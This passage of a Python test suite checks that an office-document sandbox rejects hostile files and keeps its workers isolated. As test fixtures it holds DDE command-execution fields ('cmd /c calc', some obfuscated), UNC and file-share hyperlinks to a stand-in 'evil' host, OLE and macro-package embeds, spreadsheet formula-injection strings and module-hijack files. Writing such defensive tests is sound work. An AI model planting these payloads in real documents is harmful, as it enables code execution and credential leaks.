            assert b"DDEAUTO" not in zf.read("word/document.xml")

    # DDEAUTO inside word/comments.xml is also rejected!
    bad_comment_xml = (
        b'<?xml version="1.0" encoding="UTF-8"?><w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        b'<w:comment w:id="1" w:author="A"><w:p><w:fldSimple w:instr="DDEAUTO calc"/></w:p></w:comment></w:comments>'
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(_tamper(doc_ok, add={"word/comments.xml": bad_comment_xml}), fmt="docx")

    # 8b. Final blockers 2a, 2b, 2d:
    # - ISO-Strict externalLink + <ddeLink> in renamed folder q/el.xml -> REJECTED!
    # - ISO-Strict oleObject in renamed folder obj/o1.bin -> REJECTED!
    # - Nested QUOTE-field obfuscation `{ {QUOTE "DDE"} AUTO cmd "/c calc" }` & quoted `"DDEAUTO"` -> REJECTED!
    # - Benign TOC with `HYPERLINK \l "chap1"` internal bookmark -> ALLOWED and visible text preserved!
    strict_dde_xl = _tamper(
        xl_ok,
        replace={
            "xl/_rels/workbook.xml.rels": (
                b"</Relationships>",
                b'<Relationship Id="rId81" Type="http://purl.oclc.org/ooxml/officeDocument/relationships/externalLink" Target="../q/el.xml"/></Relationships>',
            )
        },
        add={
            "q/el.xml": (
                b'<?xml version="1.0" encoding="UTF-8"?>'
                b'<externalLink xmlns="http://purl.oclc.org/ooxml/spreadsheetml/main">'
                b'<ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>'
            )
        },
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(strict_dde_xl, fmt="xlsx")

    strict_ole_doc = _tamper(
        doc_ok,
        replace={
            "word/_rels/document.xml.rels": (
                b"</Relationships>",
                b'<Relationship Id="rId82" Type="http://purl.oclc.org/ooxml/officeDocument/relationships/oleObject" Target="../obj/o1.bin"/></Relationships>',
            )
        },
        add={"obj/o1.bin": b"FAKE_OLE"},
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(strict_ole_doc, fmt="docx")

    # Package relationship (embedded macro-enabled .xlsm in renamed folder) -> REJECTED in Transitional & Strict AND orphaned part dropped!
    for pkg_rel in (
        b"http://schemas.openxmlformats.org/officeDocument/2006/relationships/package",
        b"http://purl.oclc.org/ooxml/officeDocument/relationships/package",
    ):
        pkg_doc = _tamper(
            doc_ok,
            replace={
                "word/_rels/document.xml.rels": (
                    b"</Relationships>",
                    b'<Relationship Id="rId83" Type="' + pkg_rel + b'" Target="../obj/p1.xlsm"/></Relationships>',
                )
            },
            add={"obj/p1.xlsm": b"FAKE_XLSM"},
        )
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(pkg_doc, fmt="docx")
        cleaned_pkg, _ = mutate_docx(pkg_doc, [{"op": "replace_text", "find": "Hi", "replace": "Clean"}], provenance=prov)
        with zipfile.ZipFile(io.BytesIO(cleaned_pkg), "r") as zf:
            assert "obj/p1.xlsm" not in zf.namelist()

    # Quoted, unquoted, single-quote-delimiter, and backslash-arg UNC/file paths after HYPERLINK -> REJECTED!
    for unc_instr in (
        b'HYPERLINK \\l "bm" "\\\\evil\\share"',
        b'HYPERLINK \\l "bm" \\\\evil\\share',
        b'HYPERLINK \\\\evil\\share',
        b'HYPERLINK \\l \\\\evil\\share',
        b"HYPERLINK \\l 'x file://evil/share/a.docx'",
        b'HYPERLINK ""',
    ):
        unc_hl = b'<w:p><w:fldSimple w:instr="' + unc_instr.replace(b'"', b"&quot;") + b'"/></w:p>'
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(
                _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", unc_hl + b"</w:body>")}), fmt="docx"
            )

    # Benign double-quoted format with inner single quotes (e.g. DATE \@ "d 'of' MMMM") stays allowed!
    safe_date = b'<w:p><w:fldSimple w:instr="DATE \\@ &quot;d \'of\' MMMM&quot;"/></w:p>'
    verify_office_output_invariants(
        _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", safe_date + b"</w:body>")}), fmt="docx"
    )

    # Tracked-deleted DDEAUTO, tracked-deleted backslash escaping, and w:ins PAGE masking w:del DDEAUTO -> REJECTED!
    del_instr_dde = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:del w:id="11" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText> DDEAUTO cmd /c calc </w:delInstrText></w:r></w:del>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    del_backslash_hl = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText>HYPERLINK \\l "a</w:instrText></w:r>'
        b'<w:del w:id="12" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText>\\</w:delInstrText></w:r></w:del>'
        b'<w:r><w:instrText>" </w:instrText></w:r>'
        b'<w:del w:id="13" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText>\\</w:delInstrText></w:r></w:del>'
        b'<w:r><w:instrText>"file://evil/share/x.docx</w:instrText></w:r>'
        b'<w:del w:id="14" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText>\\</w:delInstrText></w:r></w:del>'
        b'<w:r><w:instrText>"</w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    ins_masking_del_dde = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:ins w:id="15" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:instrText> PAGE </w:instrText></w:r></w:ins>'
        b'<w:del w:id="16" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText> DDEAUTO cmd /c calc </w:delInstrText></w:r></w:del>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    del_instrtext_backslash_hl = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText>HYPERLINK \\l "x</w:instrText></w:r>'
        b'<w:del w:id="17" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:instrText>\\</w:instrText></w:r></w:del>'
        b'<w:r><w:instrText>" file://evil/share/a.docx "</w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    for hostile_field in (del_instr_dde, del_backslash_hl, ins_masking_del_dde, del_instrtext_backslash_hl):
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(
                _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", hostile_field + b"</w:body>")}), fmt="docx"
            )

    nested_quote_dde = (
        b'<w:p>'
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText> QUOTE "DDE" </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b'<w:r><w:instrText> AUTO cmd "/c calc" </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", nested_quote_dde + b"</w:body>")}), fmt="docx"
        )
    quoted_dde = (
        b'<w:p><w:fldSimple w:instr=\'"DDEAUTO" cmd /c calc\'/></w:p>'
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", quoted_dde + b"</w:body>")}), fmt="docx"
        )

    # 2d: Safe TOC + internal `HYPERLINK \l "chap1"` bookmark preserves visible text and passes invariant check!
    safe_toc = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText> TOC \\o "1-3" \\h </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText> HYPERLINK \\l "_Toc123" </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
        b"<w:r><w:t>Chapter 1 Intro</w:t></w:r>"
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    toc_doc = _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", safe_toc + b"</w:body>")})
    verify_office_output_invariants(toc_doc, fmt="docx")
    mut_toc, _ = mutate_docx(toc_doc, [{"op": "replace_text", "find": "Hi", "replace": "Updated"}], provenance=prov)
    with zipfile.ZipFile(io.BytesIO(mut_toc), "r") as zf:
        assert b"Chapter 1 Intro" in zf.read("word/document.xml")

    # 9. Issue 5 & 2c: 1,000 custom properties & hostile server inspect payloads (incl. 300KB `family`) stay <= MAX_INSPECT_JSON_BYTES;
    #    encrypted ZIP entry fails closed cleanly in _scan_zip_xml!
    import json

    from sandbox_mcp.office import MAX_INSPECT_JSON_BYTES
    from sandbox_mcp.server import _cap_server_inspect_payload, _scan_zip_xml

    props_xml = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" '
        'xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">'
        + "".join(
            f'<property fmtid="{{D5CDD505-2E9C-101B-9397-08002B2CF9AE}}" pid="{i+2}" name="Prop_{i}"><vt:lpwstr>{"V" * 250}</vt:lpwstr></property>'
            for i in range(1000)
        )
        + "</Properties>"
    ).encode("utf-8")
    bloated_doc = _tamper(doc_ok, add={"docProps/custom.xml": props_xml})
    assert len(json.dumps(inspect_docx(bloated_doc), default=str)) <= MAX_INSPECT_JSON_BYTES

    hostile_unknown = _cap_server_inspect_payload({"family": "word", "evil_blob": "X" * 300_000})
    assert len(json.dumps(hostile_unknown, default=str)) <= MAX_INSPECT_JSON_BYTES and "evil_blob" not in hostile_unknown
    hostile_huge_blk = _cap_server_inspect_payload({"family": "word", "blocks": [{"content": "X" * 200_000}]})
    assert len(json.dumps(hostile_huge_blk, default=str)) <= MAX_INSPECT_JSON_BYTES and hostile_huge_blk["truncated"] is True
    hostile_huge_family = _cap_server_inspect_payload({"family": "F" * 300_000, "processor": "P" * 300_000})
    assert len(json.dumps(hostile_huge_family, default=str)) <= MAX_INSPECT_JSON_BYTES and hostile_huge_family["truncated"] is True

    # Encrypted ZIP entry flag (bit 0 of general purpose bit flag) cleanly returns refusal, never raises RuntimeError!
    enc_buf = bytearray(doc_ok)
    enc_buf[6] |= 0x01  # set encrypted flag on first local header
    cd_pos = enc_buf.find(b"PK\x01\x02")
    if cd_pos != -1:
        enc_buf[cd_pos + 8] |= 0x01
    enc_res = _scan_zip_xml(bytes(enc_buf))
    assert enc_res is not None and "refused" in enc_res.lower()


def test_h1_n9_executor_sandbox_isolation_anti_hijack_timeout_and_determinism():
    """H1, N9 & Issue 3: Executor sandbox blocks /work module shadowing (`zipfile.py`, `json.py`, `HOME=/work`),
    runs credential-free with bounded threads, enforces timeout & concurrency, and yields deterministic output."""
    import asyncio
    import os
    import tempfile

    from sandbox_mcp.backends.local import LocalBackend
    from sandbox_mcp.office import verify_office_output_invariants
    from sandbox_mcp.office_worker import (
        OfficeWorkerError,
        _sanitized_worker_env,
        run_office_in_executor,
        run_office_worker,
    )
    from sandbox_mcp.server import _whitelist_worker_meta

    os.environ["CONCLAVE_SERVICE_TOKEN"] = "super-secret-token"
    os.environ["AWS_SECRET_ACCESS_KEY"] = "aws-secret"
    try:
        env = _sanitized_worker_env()
        assert "CONCLAVE_SERVICE_TOKEN" not in env and "AWS_SECRET_ACCESS_KEY" not in env
        assert env["RAYON_NUM_THREADS"] == "2" and env["MALLOC_ARENA_MAX"] == "2"
    finally:
        os.environ.pop("CONCLAVE_SERVICE_TOKEN", None)
        os.environ.pop("AWS_SECRET_ACCESS_KEY", None)

    # Issue 3 / N6: forged meta keys are stripped by _whitelist_worker_meta!
    clean_meta = _whitelist_worker_meta({"processor": "ok", "content_sha256": "forged", "watermark": "forged", "sources": ["fake"]})
    assert clean_meta == {"processor": "ok"}

    prov = _prov()
    params = {"format": "xlsx", "title": "Determinism", "tables": [{"name": "T", "columns": ["K", "V"], "rows": [["a", 10.0]]}]}

    async def _run_all():
        with tempfile.TemporaryDirectory() as td:
            backend = LocalBackend(td)
            handle = await backend.create("sb_test", "python")
            try:
                # Issue 3 (p9 probe): Plant hostile shadowing modules directly in /work!
                await backend.put_file(handle, "zipfile.py", b'raise RuntimeError("HIJACKED zipfile")\n')
                await backend.put_file(handle, "json.py", b'raise RuntimeError("HIJACKED json")\n')
                await backend.put_file(handle, "duke_sheets.py", b'raise RuntimeError("HIJACKED duke_sheets")\n')

                r1, r2, r3 = await asyncio.gather(
                    run_office_in_executor(backend, handle, "create", params=dict(params), provenance=prov),
                    run_office_in_executor(backend, handle, "create", params=dict(params), provenance=prov),
                    run_office_worker("create", params=dict(params), provenance=prov),
                )
                assert r1["data"] == r2["data"] == r3["data"]
                verify_office_output_invariants(r1["data"], fmt="xlsx", expected_provenance=prov)

                # Timeout enforcement raises sanitized OfficeWorkerError
                with pytest.raises(OfficeWorkerError, match="timed out"):
                    await run_office_worker("create", params=dict(params), provenance=prov, timeout_s=0.001)
            finally:
                await backend.destroy(handle)

    asyncio.run(_run_all())


def test_escape_spreadsheet_text_handles_leading_whitespace_control_chars_and_negative_numbers():
    from sandbox_mcp.office import escape_spreadsheet_text

    # Formula triggers at start or after leading spaces, plus leading tabs/newlines, get prefixed with `'`.
    assert escape_spreadsheet_text("=1+1") == "'=1+1"
    assert escape_spreadsheet_text(" =1+1") == "' =1+1"
    assert escape_spreadsheet_text("  +SUM(A1:A2)") == "'  +SUM(A1:A2)"
    assert escape_spreadsheet_text(" -1+1") == "' -1+1"
    assert escape_spreadsheet_text("  @SUM(1,2)") == "'  @SUM(1,2)"
    assert escape_spreadsheet_text("-1+1") == "'-1+1"
    assert escape_spreadsheet_text("\tplain") == "'\tplain"
    assert escape_spreadsheet_text("\t-42") == "'\t-42"
    assert escape_spreadsheet_text("\nplain") == "'\nplain"
    assert escape_spreadsheet_text("\rplain") == "'\rplain"
    assert escape_spreadsheet_text("\x00 =1+1") == "' =1+1"

    # Plain real numbers (including negative ones) stay untouched.
    assert escape_spreadsheet_text("-42") == "-42"
    assert escape_spreadsheet_text("-3.14") == "-3.14"
    assert escape_spreadsheet_text("-0.5") == "-0.5"
    assert escape_spreadsheet_text("42") == "42"
    assert escape_spreadsheet_text("hello") == "hello"
    assert escape_spreadsheet_text("") == ""

    # End-to-end workbook creation + CSV export preserves negative numbers while neutralizing leading-space formulas.
    wb_bytes, _ = create_xlsx(
        title="Formula Guard",
        tables=[
            {
                "name": "Check",
                "columns": ["Label", "Value", "Note"],
                "rows": [["Loss", -42, " =1+1"], ["Delta", "-3.14", "\t=CMD()"]],
            }
        ],
        provenance=_prov(),
    )
    csv_out = export_office_content(wb_bytes, filename="guard.xlsx", table_format="csv")["content"]
    assert "'-42" not in csv_out and "-42" in csv_out
    assert "'-3.14" not in csv_out and "-3.14" in csv_out
    assert "' =1+1" in csv_out
    assert "'\t=CMD()" in csv_out



def _absolute_targets(deck: bytes) -> bytes:
    """The same deck with package-absolute relationship targets, which python-pptx and hand-written decks use."""
    import posixpath
    import re

    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(deck)) as src, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as dst:
        for name in src.namelist():
            data = src.read(name)
            if name.startswith("ppt/") and name.endswith(".rels"):
                base = posixpath.dirname(posixpath.dirname(name))
                data = re.sub(
                    r'Target="(?!/)([^":]+)"',
                    lambda m, base=base: f'Target="/{posixpath.normpath(posixpath.join(base, m.group(1)))}"',
                    data.decode(),
                ).encode()
            dst.writestr(name, data)
    return out.getvalue()


def test_a_deck_with_absolute_relationship_targets_can_be_mutated():
    from sandbox_mcp.office import verify_office_output_invariants

    made, _ = create_pptx(
        title="Deck", provenance=_prov(),
        sections=[{"heading": "One", "text": "Alpha", "notes": "First"}, {"heading": "Two", "text": "Beta", "notes": "Second"}],
    )  # fmt: skip
    deck = _absolute_targets(made)
    with zipfile.ZipFile(io.BytesIO(deck)) as z:
        assert 'Target="/ppt/slides/slide1.xml"' in z.read("ppt/_rels/presentation.xml.rels").decode()

    same, _ = mutate_pptx(deck, [{"op": "replace_text", "find": "nowhere", "replace": "nowhere"}], provenance=_prov())
    verify_office_output_invariants(same, original_bytes=deck, fmt="pptx", expected_provenance=_prov())
    before = len(inspect_pptx(deck)["slides"])
    assert len(inspect_pptx(same)["slides"]) == before

    noted, _ = mutate_pptx(deck, [{"op": "set_speaker_notes", "slide_index": before - 1, "notes": "Rewritten"}], provenance=_prov())
    with zipfile.ZipFile(io.BytesIO(noted)) as z:
        notes = [z.read(n).decode() for n in z.namelist() if n.startswith("ppt/notesSlides/notesSlide")]
    assert sum("Rewritten" in n for n in notes) == 1 and not any("Second" in n for n in notes)

    fewer, _ = mutate_pptx(deck, [{"op": "delete_slide", "slide_index": before - 1}], provenance=_prov())
    with zipfile.ZipFile(io.BytesIO(fewer)) as z:
        left = [z.read(n).decode() for n in z.namelist() if n.startswith("ppt/notesSlides/notesSlide")]
    assert len(inspect_pptx(fewer)["slides"]) == before - 1
    assert not any("Second" in n for n in left) and any("First" in n for n in left)


def test_office_errors_say_what_went_wrong():
    import asyncio

    from sandbox_mcp.office_worker import OfficeWorkerError, _safe_error_message, run_office_worker

    deck, _ = create_pptx(title="Deck", provenance=_prov(), sections=[{"heading": "One", "text": "Alpha"}])
    book, _ = create_xlsx(title="Book", provenance=_prov(), tables=[{"name": "T", "columns": ["K"], "rows": [["a"]]}])
    memo, _ = create_docx(title="Memo", provenance=_prov(), sections=[{"heading": "One", "text": "Alpha"}])

    def refusal(data: bytes, *operations) -> str:
        params = {"filename": None, "operations": list(operations)}
        with pytest.raises(OfficeWorkerError) as failed:
            asyncio.run(run_office_worker("mutate", data=data, params=params, provenance=_prov()))
        return str(failed.value)

    fine = {"op": "replace_text", "find": "a", "replace": "b"}
    assert refusal(deck, fine, {"op": "replace_text", "old": "a", "new": "b"}) == (
        "operation 1 (replace_text) is missing `find`; fields given: new, old"
    )
    assert refusal(book, {"op": "set_cell", "value": 1}) == "operation 0 (set_cell) is missing `cell`; fields given: value"
    assert "operation 0 (replace_text) is missing `find`" in refusal(memo, {"op": "replace_text", "replace": "b"})
    assert refusal(deck, "replace_text") == "operation 0 must be an object with an `op`, not str"
    assert "unsupported PowerPoint mutation op: noop" in refusal(deck, {"op": "noop"})

    broken = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(deck)) as src, zipfile.ZipFile(broken, "w") as dst:
        for name in src.namelist():
            if name != "ppt/slides/slide1.xml":
                dst.writestr(name, src.read(name))
    assert "slide1.xml" in refusal(broken.getvalue(), fine)

    assert _safe_error_message(KeyError("x")) == "KeyError: 'x'"
    assert _safe_error_message(RuntimeError("one\n  two")) == "RuntimeError: one two"
    assert _safe_error_message(RuntimeError()) == "RuntimeError"
    assert len(_safe_error_message(ValueError("x" * 5000))) == 300


def test_csv_saved_with_semicolons_is_shown_with_its_figures_whole():
    # What Excel saves where the decimal mark is a comma. The dot in 1.250 marks thousands, so it must not become 1.25.
    data = b'Name;Amount;Units\r\nAcme;1.250,50;1.250\r\n\r\n"Beta; Co";300;=1+1\r\n'
    rows = inspect_xlsx(data, filename="eu.csv")["sheets"][0]["rows"]
    assert {c["cell"]: c["value"] for r in rows for c in r["cells"]} == {
        "A1": "Name", "B1": "Amount", "C1": "Units",
        "A2": "Acme", "B2": "1.250,50", "C2": "1.250",
        "A4": "Beta; Co", "B4": "300", "C4": "=1+1",
    }
    shown = export_office_content(data, filename="eu.csv", table_format="markdown")["content"]
    assert "| Acme | 1.250,50 | 1.250 |" in shown

    # Commas between the fields, semicolons only in the text.
    plain = export_office_content(b"Name,Notes\nAcme,a; b\nBeta,none\n", filename="p.csv", table_format="markdown")["content"]
    assert "| Acme | a; b |" in plain


def test_csv_cells_are_shown_as_the_file_has_them():
    # DukeSheets' own import turned 1 and yes into TRUE, 00123 into 123 and 1E5 into 100000.
    written = [
        "1", "0", "2", "-3", "0.1", "1234.5", "00123", "12345678901234567890", "123456789012345", "1E5", "1.50", "+441234",
        "true", "yes", "no", "NaN", "2025-12-31", "31.12.2025", "1,250", "5%", "=1+1",
    ]
    data = ("Name,Code\n" + "".join(f'r,"{v}"\n' for v in written)).encode()
    cells = {c["cell"]: c for r in inspect_xlsx(data, filename="ids.csv")["sheets"][0]["rows"] for c in r["cells"]}
    assert [cells[f"B{i}"]["formatted"] for i in range(2, len(written) + 2)] == written
    # Plain numbers are still numbers, and nothing else is.
    values = [cells[f"B{i}"]["value"] for i in range(2, len(written) + 2)]
    assert values == [1.0, 0.0, 2.0, -3.0, 0.1, 1234.5, *written[6:]]
    assert not any(isinstance(v, bool) for v in values)
    shown = export_office_content(data, filename="ids.csv", table_format="markdown")["content"]
    assert all(f"| r | {v} |" in shown for v in written)

    # Blank lines count, as in Excel, and a row may be shorter or longer than the others.
    rows = inspect_xlsx(b"a,b\n\n1,2,3\nx\n", filename="gaps.csv")["sheets"][0]["rows"]
    assert [(c["cell"], c["value"]) for r in rows for c in r["cells"]] == [
        ("A1", "a"), ("B1", "b"), ("A3", 1.0), ("B3", 2.0), ("C3", 3.0), ("A4", "x"),
    ]
